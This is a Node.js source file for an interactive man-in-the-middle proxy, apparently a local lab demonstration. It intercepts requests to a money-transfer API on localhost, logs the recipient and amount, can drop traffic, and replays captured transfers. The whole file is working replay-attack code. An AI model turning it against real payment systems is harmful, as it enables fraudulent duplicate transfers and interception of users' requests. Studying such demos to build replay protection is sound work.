const http = require('http');
const readline = require('readline');

const rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout
});

const MITM_PORT = 3001;
const REAL_SERVER_PORT = 3000;

const capturedRequests = [];
const MAX_CAPTURED = 10;

let relayEnabled = true;

console.log(`[MITM] Proxy starting...`);
console.log(`[MITM] Clients connect to: http://localhost:${MITM_PORT}`);
console.log(`[MITM] Forwarding to: http://localhost:${REAL_SERVER_PORT}`);
console.log(`[MITM] Commands: p=pause, c=continue, r=replay, l=list, q=quit`);
console.log('');

const server = http.createServer(async (req, res) => {
    if (req.method === 'POST') {
        let body = '';
        req.on('data', chunk => {
            body += chunk.toString();
        });
        
        req.on('end', async () => {
            const requestInfo = {
                method: req.method,
                url: req.url,
                headers: req.headers,
                body: body,
                timestamp: new Date().toISOString()
            };
            
            if (req.url === '/api/transfer' && capturedRequests.length < MAX_CAPTURED) {
                capturedRequests.push(requestInfo);
                console.log(`[MITM] Captured request #${capturedRequests.length}: ${req.method} ${req.url}`);
                try {
                    const data = JSON.parse(body);
                    console.log(`[MITM]    To: ${data.to}, Amount: ${data.amount}`);
                } catch(e) {}
            }
            
            if (relayEnabled) {
                try {
                    const options = {
                        hostname: 'localhost',
                        port: REAL_SERVER_PORT,
                        path: req.url,
                        method: req.method,
                        headers: {
                            'Content-Type': 'application/json',
                            'Content-Length': Buffer.byteLength(body)
                        }
                    };
                    
                    const proxyReq = http.request(options, (proxyRes) => {
                        let responseData = '';
                        proxyRes.on('data', chunk => {
                            responseData += chunk;
                        });
                        proxyRes.on('end', () => {
                            res.writeHead(proxyRes.statusCode, proxyRes.headers);
                            res.end(responseData);
                            
                            if (req.url === '/api/transfer') {
                                console.log(`[MITM] Forwarded: ${req.method} ${req.url}`);
                            }
                        });
                    });
                    
                    proxyReq.on('error', (err) => {
                        console.error(`[MITM] Error: ${err.message}`);
                        res.writeHead(502);
                        res.end(JSON.stringify({ success: false, error: 'Bad Gateway' }));
                    });
                    
                    proxyReq.write(body);
                    proxyReq.end();
                    
                } catch (err) {
                    console.error(`[MITM] Error: ${err.message}`);
                    res.writeHead(500);
                    res.end(JSON.stringify({ success: false, error: err.message }));
                }
            } else {
                console.log(`[MITM] DROPPED: ${req.method} ${req.url}`);
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ 
                    success: false, 
                    error: 'Request dropped by MITM' 
                }));
            }
        });
    } else {
        // For GET requests (static files)
        try {
            const options = {
                hostname: 'localhost',
                port: REAL_SERVER_PORT,
                path: req.url,
                method: req.method,
                headers: req.headers
            };
            
            const proxyReq = http.request(options, (proxyRes) => {
                res.writeHead(proxyRes.statusCode, proxyRes.headers);
                proxyRes.pipe(res);
            });
            
            proxyReq.on('error', (err) => {
                console.error(`[MITM] Error: ${err.message}`);
                res.writeHead(502);
                res.end('Bad Gateway');
            });
            
            req.pipe(proxyReq);
            
        } catch (err) {
            res.writeHead(500);
            res.end('Error');
        }
    }
});

function replayRequest(index = null) {
    if (capturedRequests.length === 0) {
        console.log('[MITM] No captured requests');
        return;
    }
    
    const reqToReplay = index !== null ? capturedRequests[index] : capturedRequests[Math.floor(Math.random() * capturedRequests.length)];
    
    console.log(`[MITM] REPLAYING request to ${reqToReplay.url}`);
    
    const options = {
        hostname: 'localhost',
        port: REAL_SERVER_PORT,
        path: reqToReplay.url,
        method: reqToReplay.method,
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(reqToReplay.body)
        }
    };
    
    const replayReq = http.request(options, (res) => {
        let data = '';
        res.on('data', chunk => data += chunk);
        res.on('end', () => {
            console.log(`[MITM] REPLAY completed! Status ${res.statusCode}`);
            try {
                const response = JSON.parse(data);
                if (response.success) {
                    console.log(`[MITM] Transfer succeeded! New balance: ${response.newBalance}`);
                } else {
                    console.log(`[MITM] Transfer failed: ${response.error}`);
                }
            } catch(e) {
                console.log(`[MITM] Response: ${data.substring(0, 100)}`);
            }
        });
    });
    
    replayReq.on('error', (err) => {
        console.error(`[MITM] Replay error: ${err.message}`);
    });
    
    replayReq.write(reqToReplay.body);
    replayReq.end();
}

function askCommand() {
    rl.question('[MITM] Command (p/c/r/l/q): ', (cmd) => {
        cmd = cmd.trim().toLowerCase();
        
        switch(cmd) {
            case 'p':
                relayEnabled = false;
                console.log('[MITM] Relay PAUSED');
                break;
            case 'c':
                relayEnabled = true;
                console.log('[MITM] Relay CONTINUING');
                break;
            case 'r':
                replayRequest();
                break;
            case 'l':
                console.log(`[MITM] Captured requests (${capturedRequests.length}):`);
                capturedRequests.forEach((req, i) => {
                    try {
                        const data = JSON.parse(req.body);
                        console.log(`  ${i}: -> ${data.to}, $${data.amount}`);
                    } catch(e) {
                        console.log(`  ${i}: ${req.method} ${req.url}`);
                    }
                });
                break;
            case 'q':
                console.log('[MITM] Quitting...');
                server.close();
                rl.close();
                process.exit(0);
                break;
            default:
                console.log('[MITM] Unknown command');
        }
        
        if (cmd !== 'q') {
            setImmediate(askCommand);
        }
    });
}

server.listen(MITM_PORT, () => {
    console.log(`[MITM] Proxy listening on port ${MITM_PORT}`);
    askCommand();
});